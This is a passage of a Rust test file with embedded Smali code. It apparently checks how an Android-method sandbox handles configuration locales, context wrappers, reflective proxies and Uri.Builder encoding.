    if-ne v1, v2, :other
    invoke-virtual {v3}, Ljava/util/Locale;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :other
    const-string v0, "other"
    return-object v0
.end method

.method public static own()Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Landroid/content/res/Configuration;
    invoke-direct {v1}, Landroid/content/res/Configuration;-><init>()V
    invoke-static {v0, v1}, Ltest/SystemRes;->show(Ljava/lang/StringBuilder;Landroid/content/res/Configuration;)V

    # A copy does not follow the original.
    sget-object v2, Ljava/util/Locale;->FRANCE:Ljava/util/Locale;
    invoke-virtual {v1, v2}, Landroid/content/res/Configuration;->setLocale(Ljava/util/Locale;)V
    new-instance v3, Landroid/content/res/Configuration;
    invoke-direct {v3, v1}, Landroid/content/res/Configuration;-><init>(Landroid/content/res/Configuration;)V
    const/4 v2, 0x0
    invoke-virtual {v1, v2}, Landroid/content/res/Configuration;->setLocale(Ljava/util/Locale;)V
    invoke-static {v0, v1}, Ltest/SystemRes;->show(Ljava/lang/StringBuilder;Landroid/content/res/Configuration;)V
    invoke-static {v0, v3}, Ltest/SystemRes;->show(Ljava/lang/StringBuilder;Landroid/content/res/Configuration;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method private static show(Ljava/lang/StringBuilder;Landroid/content/res/Configuration;)V
    .registers 4
    iget-object v0, p1, Landroid/content/res/Configuration;->locale:Ljava/util/Locale;
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const/16 v1, 0x20
    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Landroid/content/res/Configuration;->getLocales()Landroid/os/LocaleList;
    move-result-object v0
    invoke-virtual {v0}, Landroid/os/LocaleList;->size()I
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    iget v0, p1, Landroid/content/res/Configuration;->densityDpi:I
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Landroid/content/res/Configuration;->getLayoutDirection()I
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const/16 v1, 0x3b
    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static appString()Ljava/lang/String;
    .registers 2
    invoke-static {}, Landroid/content/res/Resources;->getSystem()Landroid/content/res/Resources;
    move-result-object v0
    const v1, 0x7f010000
    invoke-virtual {v0, v1}, Landroid/content/res/Resources;->getString(I)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn system_resources_have_the_devices_locale_and_no_app_resources() {
    with_smali(&[("SystemRes.smali", SYSTEM_RESOURCES_SMALI)], |p| {
        let lift = lift_fn(p);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let mut call = |name| {
            let method = find_method(p, "Ltest/SystemRes;", name, "()Ljava/lang/String;");
            sess.call(&base_req(method, vec![]))
        };
        let rep = call("run");
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), "en_US");
        let rep = call("own");
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "null 00-1;null 000;fr_FR 100;"
        );
        let rep = call("appString");
        assert_eq!(rep.response.status, EvalStatus::Refused, "{rep:?}");
    })
    .expect("smali test ran");
}

const CONFIG_CONTEXT_SMALI: &str = r#"
.class public Ltest/ConfigContext;
.super Ljava/lang/Object;

.method private static locale(Landroid/content/Context;)Ljava/lang/String;
    .registers 3
    invoke-virtual {p0}, Landroid/content/Context;->getResources()Landroid/content/res/Resources;
    move-result-object v0
    invoke-virtual {v0}, Landroid/content/res/Resources;->getConfiguration()Landroid/content/res/Configuration;
    move-result-object v0
    invoke-virtual {v0}, Landroid/content/res/Configuration;->getLocales()Landroid/os/LocaleList;
    move-result-object v0
    const/4 v1, 0x0
    invoke-virtual {v0, v1}, Landroid/os/LocaleList;->get(I)Ljava/util/Locale;
    move-result-object v0
    invoke-virtual {v0}, Ljava/util/Locale;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static run(Landroid/content/Context;)Ljava/lang/String;
    .registers 8
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const/16 v6, 0x20

    new-instance v1, Landroid/content/res/Configuration;
    invoke-direct {v1}, Landroid/content/res/Configuration;-><init>()V
    const-string v2, "pl-PL"
    invoke-static {v2}, Ljava/util/Locale;->forLanguageTag(Ljava/lang/String;)Ljava/util/Locale;
    move-result-object v2
    invoke-virtual {v1, v2}, Landroid/content/res/Configuration;->setLocale(Ljava/util/Locale;)V
    invoke-virtual {p0, v1}, Landroid/content/Context;->createConfigurationContext(Landroid/content/res/Configuration;)Landroid/content/Context;
    move-result-object v3

    # Neither the default locale nor the given object changes the new context.
    sget-object v2, Ljava/util/Locale;->JAPAN:Ljava/util/Locale;
    invoke-static {v2}, Ljava/util/Locale;->setDefault(Ljava/util/Locale;)V
    invoke-virtual {v1, v2}, Landroid/content/res/Configuration;->setLocale(Ljava/util/Locale;)V
    invoke-static {v3}, Ltest/ConfigContext;->locale(Landroid/content/Context;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    invoke-static {p0}, Ltest/ConfigContext;->locale(Landroid/content/Context;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    # A wrapper has the resources of what it wraps.
    new-instance v2, Ltest/ConfigWrapper;
    invoke-direct {v2, v3}, Ltest/ConfigWrapper;-><init>(Landroid/content/Context;)V
    invoke-static {v2}, Ltest/ConfigContext;->locale(Landroid/content/Context;)Ljava/lang/String;
    move-result-object v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    # An empty configuration is the device's, also on a context that has its own.
    new-instance v1, Landroid/content/res/Configuration;
    invoke-direct {v1}, Landroid/content/res/Configuration;-><init>()V
    invoke-virtual {v2, v1}, Ltest/ConfigWrapper;->createConfigurationContext(Landroid/content/res/Configuration;)Landroid/content/Context;
    move-result-object v2
    invoke-static {v2}, Ltest/ConfigContext;->locale(Landroid/content/Context;)Ljava/lang/String;
    move-result-object v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    # The screen is the device's, and the rest is the app's.
    invoke-virtual {v3}, Landroid/content/Context;->getResources()Landroid/content/res/Resources;
    move-result-object v1
    invoke-virtual {v1}, Landroid/content/res/Resources;->getConfiguration()Landroid/content/res/Configuration;
    move-result-object v2
    iget v2, v2, Landroid/content/res/Configuration;->densityDpi:I
    invoke-virtual {v1}, Landroid/content/res/Resources;->getDisplayMetrics()Landroid/util/DisplayMetrics;
    move-result-object v4
    iget v4, v4, Landroid/util/DisplayMetrics;->densityDpi:I
    sub-int/2addr v2, v4
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const v2, 0x7f010001
    invoke-virtual {v1, v2}, Landroid/content/res/Resources;->getString(I)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    invoke-virtual {v3}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v3}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;
    move-result-object v2
    instance-of v2, v2, Landroid/app/Application;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

const CONFIG_WRAPPER_SMALI: &str = r"
.class public Ltest/ConfigWrapper;
.super Landroid/content/ContextWrapper;

.method public constructor <init>(Landroid/content/Context;)V
    .registers 2
    invoke-direct {p0, p1}, Landroid/content/ContextWrapper;-><init>(Landroid/content/Context;)V
    return-void
.end method
";

#[test]
fn configuration_context_keeps_its_own_locale() {
    let sources = [
        ("ConfigContext.smali", CONFIG_CONTEXT_SMALI),
        ("ConfigWrapper.smali", CONFIG_WRAPPER_SMALI),
    ];
    with_smali(&sources, |p| {
        let lift = lift_fn(p);
        let ctx = FakeApkCtx {
            pkg: "com.test.config".to_owned(),
            strings: HashMap::from([(0x7f01_0001, "text".to_owned())]),
            assets: HashMap::new(),
        };
        let method = find_method(
            p,
            "Ltest/ConfigContext;",
            "run",
            "(Landroid/content/Context;)Ljava/lang/String;",
        );
        let mut sess = SandboxSession::new(p, &lift, None, Some(&ctx), SandboxPolicy::default());
        let context = "Landroid/content/Context;";
        let rep = sess.call_with_constructed_args(
            &base_req(
                method,
                vec![WireValue::Unknown {
                    ty: context.into(),
                    receiver: false,
                }],
            ),
            &[(0, context.to_owned())],
        );
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "pl_PL en_US pl_PL en_US 0text com.test.configtrue"
        );
    })
    .expect("smali test ran");
}

const GREETER_SMALI: &str = r".class public interface abstract Ltest/Greeter;
.super Ljava/lang/Object;
.implements Ljava/util/concurrent/Callable;

.method public abstract greet(Ljava/lang/String;J)I
.end method

.method public abstract quiet()V
.end method
";

const PROXY_HANDLER_SMALI: &str = r#".class public Ltest/ProxyHandler;
.super Ljava/lang/Object;
.implements Ljava/lang/reflect/InvocationHandler;

.field static final log:Ljava/lang/StringBuilder;
.field static result:Ljava/lang/Object;

.method static constructor <clinit>()V
    .registers 1
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    sput-object v0, Ltest/ProxyHandler;->log:Ljava/lang/StringBuilder;
    return-void
.end method

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

# Logs the class of the proxy, the method and the arguments, then throws or returns `result`.
.method public invoke(Ljava/lang/Object;Ljava/lang/reflect/Method;[Ljava/lang/Object;)Ljava/lang/Object;
    .registers 7
    sget-object v0, Ltest/ProxyHandler;->log:Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, " "
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-static {p3}, Ljava/util/Arrays;->toString([Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "\n"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    sget-object v0, Ltest/ProxyHandler;->result:Ljava/lang/Object;
    instance-of v1, v0, Ljava/lang/Throwable;
    if-eqz v1, :return
    check-cast v0, Ljava/lang/Throwable;
    throw v0
    :return
    return-object v0
.end method
"#;

const PROXY_USE_SMALI: &str = r#".class public Ltest/ProxyUse;
.super Ljava/lang/Object;

.method static line(Ljava/lang/Object;)V
    .registers 3
    sget-object v0, Ltest/ProxyHandler;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v1, "\n"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method static line(I)V
    .registers 2
    invoke-static {p0}, Ljava/lang/String;->valueOf(I)Ljava/lang/String;
    move-result-object v0
    invoke-static {v0}, Ltest/ProxyUse;->line(Ljava/lang/Object;)V
    return-void
.end method

# Calls `greet` with `result`, and appends what it returns or throws.
.method static greet(Ltest/Greeter;Ljava/lang/Object;)V
    .registers 6
    sput-object p1, Ltest/ProxyHandler;->result:Ljava/lang/Object;
    :try
    const-string v0, "bob"
    const-wide/16 v1, 0x5
    invoke-interface {p0, v0, v1, v2}, Ltest/Greeter;->greet(Ljava/lang/String;J)I
    move-result v0
    invoke-static {v0}, Ltest/ProxyUse;->line(I)V
    :end
    .catch Ljava/lang/Throwable; {:try .. :end} :thrown
    return-void
    :thrown
    move-exception v0
    invoke-static {v0}, Ltest/ProxyUse;->line(Ljava/lang/Object;)V
    invoke-virtual {v0}, Ljava/lang/Throwable;->getCause()Ljava/lang/Throwable;
    move-result-object v0
    invoke-static {v0}, Ltest/ProxyUse;->line(Ljava/lang/Object;)V
    return-void
.end method

.method static proxy([Ljava/lang/Class;Ljava/lang/reflect/InvocationHandler;)Ljava/lang/Object;
    .registers 3
    const-class v0, Ltest/Greeter;
    invoke-virtual {v0}, Ljava/lang/Class;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v0
    invoke-static {v0, p0, p1}, Ljava/lang/reflect/Proxy;->newProxyInstance(Ljava/lang/ClassLoader;[Ljava/lang/Class;Ljava/lang/reflect/InvocationHandler;)Ljava/lang/Object;
    move-result-object v0
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 8
    new-instance v0, Ltest/ProxyHandler;
    invoke-direct {v0}, Ltest/ProxyHandler;-><init>()V
    const/4 v1, 0x1
    new-array v2, v1, [Ljava/lang/Class;
    const-class v3, Ltest/Greeter;
    const/4 v4, 0x0
    aput-object v3, v2, v4
    invoke-static {v2, v0}, Ltest/ProxyUse;->proxy([Ljava/lang/Class;Ljava/lang/reflect/InvocationHandler;)Ljava/lang/Object;
    move-result-object v5
    check-cast v5, Ltest/Greeter;

    # An int, a short that widens, a String, null, and exceptions.
    const/4 v3, 0x7
    invoke-static {v3}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v3
    invoke-static {v5, v3}, Ltest/ProxyUse;->greet(Ltest/Greeter;Ljava/lang/Object;)V
    const/16 v3, -0x8
    invoke-static {v3}, Ljava/lang/Short;->valueOf(S)Ljava/lang/Short;
    move-result-object v3
    invoke-static {v5, v3}, Ltest/ProxyUse;->greet(Ltest/Greeter;Ljava/lang/Object;)V
    const-string v3, "text"
    invoke-static {v5, v3}, Ltest/ProxyUse;->greet(Ltest/Greeter;Ljava/lang/Object;)V
    const/4 v3, 0x0
    invoke-static {v5, v3}, Ltest/ProxyUse;->greet(Ltest/Greeter;Ljava/lang/Object;)V
    new-instance v3, Ljava/lang/IllegalStateException;
    const-string v6, "own"
    invoke-direct {v3, v6}, Ljava/lang/IllegalStateException;-><init>(Ljava/lang/String;)V
    invoke-static {v5, v3}, Ltest/ProxyUse;->greet(Ltest/Greeter;Ljava/lang/Object;)V
    new-instance v3, Ljava/io/IOException;
    invoke-direct {v3, v6}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V
    invoke-static {v5, v3}, Ltest/ProxyUse;->greet(Ltest/Greeter;Ljava/lang/Object;)V

    # `Callable.call` declares `Exception`.
    :try
    invoke-interface {v5}, Ltest/Greeter;->call()Ljava/lang/Object;
    :end
    .catch Ljava/io/IOException; {:try .. :end} :declared
    goto :after
    :declared
    move-exception v3
    invoke-static {v3}, Ltest/ProxyUse;->line(Ljava/lang/Object;)V
    :after

    # The members of `Object`, called by the app and by the framework.
    sput-object v6, Ltest/ProxyHandler;->result:Ljava/lang/Object;
    invoke-interface {v5}, Ltest/Greeter;->quiet()V
    invoke-static {v5}, Ltest/ProxyUse;->line(Ljava/lang/Object;)V
    sget-object v3, Ljava/lang/Boolean;->TRUE:Ljava/lang/Boolean;
    sput-object v3, Ltest/ProxyHandler;->result:Ljava/lang/Object;
    invoke-virtual {v5, v6}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v3
    invoke-static {v3}, Ltest/ProxyUse;->line(I)V

    # The class: one for each list of interfaces.
    invoke-static {v5}, Ljava/lang/reflect/Proxy;->getInvocationHandler(Ljava/lang/Object;)Ljava/lang/reflect/InvocationHandler;
    move-result-object v3
    if-ne v3, v0, :bad
    invoke-static {v2, v0}, Ltest/ProxyUse;->proxy([Ljava/lang/Class;Ljava/lang/reflect/InvocationHandler;)Ljava/lang/Object;
    move-result-object v3
    invoke-virtual {v3}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v3
    invoke-virtual {v5}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v6
    if-ne v3, v6, :bad
    invoke-static {v3}, Ljava/lang/reflect/Proxy;->isProxyClass(Ljava/lang/Class;)Z
    move-result v6
    if-eqz v6, :bad
    invoke-virtual {v3}, Ljava/lang/Class;->getInterfaces()[Ljava/lang/Class;
    move-result-object v6
    invoke-static {v6}, Ljava/util/Arrays;->toString([Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v6
    invoke-static {v6}, Ltest/ProxyUse;->line(Ljava/lang/Object;)V
    instance-of v6, v5, Ljava/util/concurrent/Callable;
    if-eqz v6, :bad
    instance-of v6, v5, Ljava/lang/Runnable;
    if-nez v6, :bad
    const-class v6, Ltest/ProxyUse;
    aput-object v6, v2, v4
    :class
    invoke-static {v2, v0}, Ltest/ProxyUse;->proxy([Ljava/lang/Class;Ljava/lang/reflect/InvocationHandler;)Ljava/lang/Object;
    :class_end
    .catch Ljava/lang/IllegalArgumentException; {:class .. :class_end} :no_interface
    :bad
    const-string v0, "bad"
    return-object v0
    :no_interface
    move-exception v6
    invoke-static {v6}, Ltest/ProxyUse;->line(Ljava/lang/Object;)V
    sget-object v0, Ltest/ProxyHandler;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn a_proxy_hands_its_calls_to_the_handler() {
    let sources = [
        ("Greeter.smali", GREETER_SMALI),
        ("ProxyHandler.smali", PROXY_HANDLER_SMALI),
        ("ProxyUse.smali", PROXY_USE_SMALI),
    ];
    let text = run_texts("Ltest/ProxyUse;", &sources);
    let greet = "$Proxy0 public abstract int test.Greeter.greet(java.lang.String,long) [bob, 5]";
    let expected = [
        greet,
        "7",
        greet,
        "-8",
        greet,
        "java.lang.ClassCastException: Couldn't convert result of type java.lang.String to int",
        "null",
        greet,
        "java.lang.NullPointerException: Expected to unbox a 'int' primitive type but was returned null",
        "null",
        greet,
        "java.lang.IllegalStateException: own",
        "null",
        greet,
        "java.lang.reflect.UndeclaredThrowableException",
        "java.io.IOException: own",
        "$Proxy0 public abstract java.lang.Object java.util.concurrent.Callable.call() null",
        "java.io.IOException: own",
        "$Proxy0 public abstract void test.Greeter.quiet() null",
        "$Proxy0 public java.lang.String java.lang.Object.toString() null",
        "own",
        "$Proxy0 public boolean java.lang.Object.equals(java.lang.Object) [own]",
        "1",
        "[interface test.Greeter]",
        "java.lang.IllegalArgumentException: test.ProxyUse is not an interface",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

const URI_BUILDER_SMALI: &str = r#"
.class public Ltest/Uris;
.super Ljava/lang/Object;

.method private static add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    .registers 3
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const/16 v0, 0xa
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 8
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    new-instance v1, Landroid/net/Uri$Builder;
    invoke-direct {v1}, Landroid/net/Uri$Builder;-><init>()V
    const-string v2, "https"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->scheme(Ljava/lang/String;)Landroid/net/Uri$Builder;
    move-result-object v1
    const-string v2, "example.com"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->authority(Ljava/lang/String;)Landroid/net/Uri$Builder;
    move-result-object v1
    const-string v2, "a b"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->appendPath(Ljava/lang/String;)Landroid/net/Uri$Builder;
    move-result-object v1
    const-string v2, "k"
    const-string v3, "v"
    invoke-virtual {v1, v2, v3}, Landroid/net/Uri$Builder;->appendQueryParameter(Ljava/lang/String;Ljava/lang/String;)Landroid/net/Uri$Builder;
    move-result-object v1
    invoke-virtual {v1}, Landroid/net/Uri$Builder;->build()Landroid/net/Uri;
    move-result-object v4
    invoke-virtual {v4}, Landroid/net/Uri;->toString()Ljava/lang/String;
    move-result-object v4
    invoke-static {v0, v4}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    # A segment encodes its slash, encoded text stays, and null is the text "null".
    const-string v2, "c/ł"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->appendPath(Ljava/lang/String;)Landroid/net/Uri$Builder;
    const-string v2, "d%20e/f"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->appendEncodedPath(Ljava/lang/String;)Landroid/net/Uri$Builder;
    const-string v2, "x&y"
    const/4 v3, 0x0
    invoke-virtual {v1, v2, v3}, Landroid/net/Uri$Builder;->appendQueryParameter(Ljava/lang/String;Ljava/lang/String;)Landroid/net/Uri$Builder;
    const-string v2, "p q"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->fragment(Ljava/lang/String;)Landroid/net/Uri$Builder;
    invoke-static {v0, v1}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1}, Landroid/net/Uri$Builder;->build()Landroid/net/Uri;
    move-result-object v4
    invoke-virtual {v4}, Landroid/net/Uri;->getPathSegments()Ljava/util/List;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v4}, Landroid/net/Uri;->getLastPathSegment()Ljava/lang/String;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v4, v2}, Landroid/net/Uri;->getQueryParameter(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    # buildUpon of a parsed Uri: a relative path becomes absolute, null clears a part.
    const-string v2, "content://u%40v@[::1]:80?q=1+2#f"
    invoke-static {v2}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;
    move-result-object v4
    invoke-virtual {v4}, Landroid/net/Uri;->getUserInfo()Ljava/lang/String;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v4}, Landroid/net/Uri;->getHost()Ljava/lang/String;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    const-string v2, "q"
    invoke-virtual {v4, v2}, Landroid/net/Uri;->getQueryParameter(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v4}, Landroid/net/Uri;->buildUpon()Landroid/net/Uri$Builder;
    move-result-object v1
    const-string v2, "a b/c:d"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->path(Ljava/lang/String;)Landroid/net/Uri$Builder;
    const-string v2, "z=%2F"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->encodedQuery(Ljava/lang/String;)Landroid/net/Uri$Builder;
    invoke-virtual {v1, v3}, Landroid/net/Uri$Builder;->encodedFragment(Ljava/lang/String;)Landroid/net/Uri$Builder;
    invoke-virtual {v1}, Landroid/net/Uri$Builder;->build()Landroid/net/Uri;
    move-result-object v4
    invoke-static {v0, v4}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1}, Landroid/net/Uri$Builder;->clearQuery()Landroid/net/Uri$Builder;
    const-string v2, "h:1"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->authority(Ljava/lang/String;)Landroid/net/Uri$Builder;
    const-string v2, "i:1"
    invoke-static {v0, v1}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->encodedAuthority(Ljava/lang/String;)Landroid/net/Uri$Builder;
    invoke-static {v0, v1}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    # Opaque URIs.
    const-string v2, "a@b.c"
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->opaquePart(Ljava/lang/String;)Landroid/net/Uri$Builder;
    invoke-static {v0, v1}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1, v2}, Landroid/net/Uri$Builder;->encodedOpaquePart(Ljava/lang/String;)Landroid/net/Uri$Builder;
    invoke-virtual {v1}, Landroid/net/Uri$Builder;->build()Landroid/net/Uri;
    move-result-object v4
    invoke-static {v0, v4}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v4}, Landroid/net/Uri;->getPath()Ljava/lang/String;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1, v3}, Landroid/net/Uri$Builder;->scheme(Ljava/lang/String;)Landroid/net/Uri$Builder;
    :try_start
    invoke-virtual {v1}, Landroid/net/Uri$Builder;->build()Landroid/net/Uri;
    :try_end
    .catch Ljava/lang/UnsupportedOperationException; {:try_start .. :try_end} :thrown
    :done
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :thrown
    move-exception v2
    invoke-static {v0, v2}, Ltest/Uris;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    goto :done
.end method

.method public static hidden()Landroid/net/Uri;
    .registers 2
    new-instance v0, Landroid/net/Uri$Builder;
    invoke-direct {v0}, Landroid/net/Uri$Builder;-><init>()V
    const-string v1, "//not/authority"
    invoke-virtual {v0, v1}, Landroid/net/Uri$Builder;->path(Ljava/lang/String;)Landroid/net/Uri$Builder;
    invoke-virtual {v0}, Landroid/net/Uri$Builder;->build()Landroid/net/Uri;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn uri_builder_encodes_as_android_does() {
    let text = with_smali(&[("Uris.smali", URI_BUILDER_SMALI)], |p| {
        let lift = lift_fn(p);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        // The text of this one would read back with an authority.
        let method = find_method(p, "Ltest/Uris;", "hidden", "()Landroid/net/Uri;");
        let rep = sess.call(&base_req(method, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Refused, "{rep:?}");
        let method = find_method(p, "Ltest/Uris;", "run", "()Ljava/lang/String;");
        let rep = sess.call(&base_req(method, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        wire_text(rep.response.value.as_ref().unwrap())
    })
    .expect("smali test ran");
    let expected = [
        "https://example.com/a%20b?k=v",
        "https://example.com/a%20b/c%2F%C5%82/d%20e/f?k=v&x%26y=null#p%20q",
        "[a b, c/ł, d e, f]",
        "f",
        "null",
        "u@v",
        "[::1]",
        "1 2",
        "content://u%40v@[::1]:80/a%20b/c%3Ad?z=%2F",
        "content://h%3A1/a%20b/c%3Ad",
        "content://i:1/a%20b/c%3Ad",
        "content:a%40b.c",
        "content:a@b.c",
        "null",
        "java.lang.UnsupportedOperationException: An opaque URI must have a scheme.",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

const ACCOUNTS_SMALI: &str = r#"
.class public Ltest/Accounts;
.super Ljava/lang/Object;

